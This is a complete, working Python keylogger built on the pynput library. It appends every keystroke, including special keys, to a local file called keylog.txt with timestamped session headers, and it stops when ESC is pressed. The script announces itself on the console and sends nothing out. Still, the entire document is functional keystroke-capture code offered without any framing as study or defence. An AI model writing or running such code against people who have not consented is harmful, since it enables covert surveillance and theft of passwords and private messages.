from pynput import keyboard 
from datetime import datetime

log_file = open("keylog.txt", "a") 
log_file.write(f"\n\n ------Session {datetime.now()}-----\n")
print("Keylogger running... Press ESC to stop ")

def on_press(key):
    try:
        log_file.write(key.char)
    except AttributeError:
        log_file.write(f"[{key.name}]")
    log_file.flush()


def on_release(key):
    if key == keyboard.Key.esc:
        log_file.close()
        return False
    
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()